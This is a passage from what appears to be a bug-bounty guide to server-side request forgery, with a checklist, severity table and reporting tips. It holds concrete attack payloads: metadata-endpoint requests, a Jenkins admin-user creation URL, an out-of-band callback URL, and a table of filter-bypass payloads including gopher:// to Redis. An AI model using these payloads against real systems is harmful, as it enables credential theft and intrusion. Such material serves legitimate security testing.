# A record 2: 169.254.169.254 (internal, fetched)

# Send SSRF payload with rebinding domain
url=http://rebinding.example.com/
```

**Key insight:** The race condition means you need multiple requests to win. After 2-3 attempts, the DNS resolution during fetch returns the internal IP.

### CI/CD Pipeline Runner SSRF

CI/CD pipeline runners (Jenkins, GitLab CI, GitHub Actions) are high-value SSRF targets because they:
1. Fetch source code from remote repositories
2. Download dependencies from package registries
3. Execute build scripts that make network requests

**Attack vectors:**
- **Dependency confusion**: SSRF to internal package registry → malicious dependency injection
- **Source code fetch**: SSRF to internal Git server → read private repos
- **Build script execution**: SSRF to internal API → trigger build with attacker-controlled parameters

**Key endpoints:**
```bash
# Jenkins
http://127.0.0.1:8080/jenkins/api/json
http://127.0.0.1:8080/jenkins/createUser?name=attacker&password=secret&role=admin

# GitLab CI
http://127.0.0.1:8080/api/v4/projects
http://127.0.0.1:8080/api/v4/projects/1/pipelines

# GitHub Actions (self-hosted)
http://127.0.0.1:8080/api/v3/repos
```

### Internal Network Enumeration via SSRF

When blind SSRF is confirmed, you can enumerate the internal network:

**Port scanning via timing:**
```bash
# Open port → fast response (connection established)
url=http://10.0.0.1:80/

# Closed port → slow response (connection refused or timeout)
url=http://10.0.0.1:9999/
```

**Service identification via error messages:**
```bash
# Different services return different error messages
http://127.0.0.1:6379/ → "Redis" in error
http://127.0.0.1:9200/ → "Elasticsearch" in error
http://127.0.0.1:5601/ → "Kibana" in error
```

**Hostname leakage:**
```bash
# Some services leak hostname in error messages
http://127.0.0.1:8080/ → "Server: internal-service-name" in response headers
```

### Blind SSRF to Full-Read Escalation

Blind SSRF (callback only, no body) can be escalated to full-read by:

1. **Response reflection**: Find an endpoint that reflects the fetched content back to you
2. **Error message leakage**: Different internal services return different error messages → use as oracle
3. **Timing-based oracle**: Response time differences reveal port/service status
4. **Protocol smuggling**: Write data to a file via gopher:// → read it via another SSRF vector

**Example escalation:**
```bash
# Blind: only confirm callback
url=https://YOUR.callback.com/test

# Escalate to full-read: find endpoint that reflects content
url=http://169.254.169.254/latest/meta-data/ → 401 (distinct from 200 on external)
```

---

## Quick Reference: SSRF Hunting Checklist

1. **Map URL-input parameters** — spider JS, check API docs, find link-preview/webhook/import features
2. **Set up OOB callback** — Burp Collaborator / interactsh / canarytokens
3. **Send callback URL first** — blind SSRF check before anything else
4. **Test cloud metadata** — GCP/AWS/Azure IMDSv1 endpoints
5. **Test localhost + internal ports** — K8s, etcd, Redis, Elasticsearch, Prometheus
6. **Check redirect-based SSRF** — 30x redirects to internal addresses
7. **Test JavaScript execution contexts** — headless browser/PDF → fetch/DNS exfil
8. **Enumerate internal network** — timing differences, port scanning via response time
9. **Chain findings** — cloud credentials → ATO, Redis → RCE, K8s secrets → cluster compromise
10. **Document full chain** — screenshots of each hop before reporting

---

## Severity Scoring Guide

| Finding Type | Severity | Example |
|--------------|----------|---------|
| Cloud metadata token theft | **Critical** | AWS IAM role credentials → full account compromise |
| Kubernetes cluster secret read | **Critical** | All namespace secrets → cluster-wide compromise |
| RCE via protocol smuggling | **High** | gopher://Redis → cron job → command execution |
| Internal admin API access | **High** | Unauthenticated admin endpoints → data exfil |
| Full-read SSRF to internal services | **Medium-High** | Read internal APIs, config files, secrets |
| Blind SSRF (callback only) | **Medium** | Confirmed outbound request, no body returned |
| Redirect-based SSRF | **Medium** | Allowlist bypass via 30x redirects |
| DNS rebinding TOCTOU | **Medium-High** | Bypass allowlist via DNS race condition |

---

## Report Writing Tips

1. **Lead with impact**: "SSRF reaches AWS IMDSv1 → IAM role credentials → full cloud account compromise"
2. **Show the chain**: Each hop with screenshots (OOB callback → metadata token → privilege escalation)
3. **Quantify blast radius**: How many resources are accessible? What data is exposed?
4. **Include reproduction steps**: Exact payloads, headers, timing
5. **Note the root cause**: Why did this happen? (Missing validation, redirect following, protocol smuggling)
6. **Suggest remediation**: IMDSv2, metadata concealment proxy, URL validation, protocol blocklist

---

## Enhanced Bypass Techniques Summary

| Technique | Example | Bypasses |
|-----------|---------|----------|
| IPv6 mapped addresses | `http://[::ffff:127.0.0.1]/` | IPv4 blocklist |
| Decimal IP encoding | `http://2130706433/` | String-based blocklist |
| Hex IP encoding | `http://0x7f000001/` | String-based blocklist |
| Octal IP encoding | `http://0177.0.0.1/` | String-based blocklist |
| Short form | `http://127.1/` | Full-IP blocklist |
| DNS rebinding | `http://rebinding.example.com/` | Allowlist (TOCTOU) |
| Protocol confusion | `gopher://127.0.0.1:6379/` | Scheme allowlist |
| Redirect chain | `https://allowlisted.com → 301 → http://169.254.169.254/` | Initial URL validation |
| Base64 encoding | `GET /proxy/aHR0cDovLzE2OS4yNTQuMTY5LjI1NC8=/x.js` | WAF/allowlist (app-layer) |
| Double URL encoding | `url=http%253A%252F%252F169.254.169.254%252F` | Single-decode filters |
| Path normalization | `GET /;/;/resource/md/get/url?url=...` | Edge vs origin path handling |
| Trailing dot/slash | `http://169.254.169.254./` | Parser edge cases |
| Null byte | `http://169.254.169.254%00` | C-string truncation |
| Unicode homoglyphs | `http://l69.254.169.254/` | String-based blocklist |

---

## Final Note

SSRF is one of the most versatile vulnerability classes. It chains into:
- **Cloud credential theft** → account takeover
- **Kubernetes cluster compromise** → full cluster secret read
- **RCE via protocol smuggling** → Redis/Memcached command execution
- **Internal network enumeration** → port scanning, service identification
- **Supply chain attacks** → malicious dependency injection via CI/CD runners

The key to successful SSRF hunting is **OOB verification discipline**: never claim blind SSRF without a confirmed callback. And always test the full chain — from initial access to final impact.
